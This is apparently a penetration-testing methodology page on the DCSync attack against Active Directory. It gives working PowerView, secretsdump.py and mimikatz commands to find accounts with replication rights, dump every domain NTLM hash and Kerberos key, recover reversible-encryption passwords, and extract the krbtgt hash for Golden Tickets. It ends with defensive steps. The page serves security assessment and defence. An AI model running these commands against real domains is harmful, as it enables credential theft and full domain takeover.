---
layout: book
title: "DCSync"
subtitle: "Ask a domain controller to replicate password data, using the replication rights that real domain controllers have"
permalink: /methodology/ad-enumeration/dcsync/
---

DCSync steals the AD password database without touching the DC's disk. It uses the Directory Replication Service Remote Protocol (MS-DRSR), which domain controllers use to replicate with each other. You ask a DC to send password data, and it does, provided your account has the replication rights.

The rights come from two extended rights on the domain object:

- `DS-Replication-Get-Changes` (GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`)
- `DS-Replication-Get-Changes-All` (GUID `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`)

Both are needed. The second one, which allows replication of secret attributes, is the one that matters for password hashes.

## Who has the rights

Normally only domain controllers, Domain Admins and Enterprise Admins have these rights. Any other account with them is a finding. Accounts often get them through:

- A direct ACE on the domain object (found with `Get-ObjectAcl` or BloodHound's "DCSync" edge).
- Membership in a group that has them, such as an Exchange-related group in some installs.
- `WriteDACL` on the domain object, which lets an attacker add the rights to their own account first.

## Checking an account's rights

Get the account's SID and check its membership:

```powershell
Get-DomainUser -Identity USER_D | select samaccountname,objectsid,memberof,useraccountcontrol | fl
```

Read the ACLs on the domain object for the replication rights and the SID:

```powershell
$sid = "S-1-5-21-DOMAIN-SID-RID"
Get-ObjectAcl "DC=CORP,DC=LOCAL" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights, SecurityIdentifier, ObjectAceType | fl
```

Each matching line shows an allow ACE for one of the replication rights.

## Performing the attack with secretsdump.py

Dump every NTLM hash and Kerberos key in the domain:

```bash
secretsdump.py -outputfile corp_hashes -just-dc CORP.LOCAL/USER_D@DC_IP
```

Narrow the output:

| Flag | Output |
| --- | --- |
| `-just-dc-ntlm` | NTLM hashes only |
| `-just-dc-user USERNAME` | One account only |
| `-user-status` | Include the enabled or disabled status, so you can drop disabled accounts from the cracking list |

The `-outputfile` option writes the results to files, so you can crack them later.

## Reversible encryption

An account with **Store password using reversible encryption** set does not store its password in cleartext. It stores the password encrypted with RC4, and the decryption key is in the registry on the DC, which a Domain Admin can read. `secretsdump.py` decrypts these passwords while it dumps the NTDS data, so you get the cleartext.

Find accounts with the flag set:

```powershell
Get-ADUser -Filter 'userAccountControl -band 128' -Properties userAccountControl
```

PowerView gives the same result:

```powershell
Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} | select samaccountname,useraccountcontrol
```

In one lab, one service account had this flag set.

## Using mimikatz

Mimikatz does the same from Windows. Run it in the context of the account that holds the replication rights. `runas /netonly` creates a process with those credentials, without changing your local logon:

```text
runas /netonly /user:CORP\USER_D powershell
```

Then, inside mimikatz:

```text
mimikatz # privilege::debug
mimikatz # lsadump::dcsync /domain:CORP.LOCAL /user:CORP\administrator
```

## After DCSync

The `krbtgt` hash lets you forge Golden Tickets, which give persistent access to the whole domain. Dump it when you need persistence to be assessed, but treat the value as extremely sensitive.

```bash
secretsdump.py -just-dc-user CORP/krbtgt CORP.LOCAL/USER_D@DC_IP
```

## Defensive notes

- Remove replication rights from everything except domain controllers and the groups that need them, such as Azure AD Connect's sync account (check this list against your own environment).
- Alert on event 4662 for the replication GUIDs above, from any account that is not a DC.
- Clear the reversible-encryption flag from accounts that do not need it.
- If DCSync has happened, reset the `krbtgt` password twice (with time between resets), and reset every account whose hash was exposed.
